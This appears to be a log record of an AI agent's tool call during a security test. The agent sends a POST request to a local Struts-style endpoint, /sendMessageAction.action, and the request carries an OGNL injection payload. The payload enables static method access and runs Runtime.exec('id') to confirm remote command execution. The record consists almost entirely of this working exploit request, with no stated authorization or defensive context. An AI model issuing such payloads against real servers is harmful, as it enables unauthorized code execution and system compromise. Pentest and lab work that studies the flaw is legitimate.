# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, look for uid or command output in response body","directly_call_identifier":"try_ognl_param_injection","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","keyword":"uid","method":"POST","packet":"POST /sendMessageAction.action HTTP/1.1\r\nHost: 127.0.0.1:32806\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 187\r\n\r\nmessage=test\u0026%23_memberAccess%5b%22allowStaticMethodAccess%22%5d=true\u0026%23a=%40java.lang.Runtime%40getRuntime().exec('id').getInputStream()","show-request":"yes","timeout":15}}
```

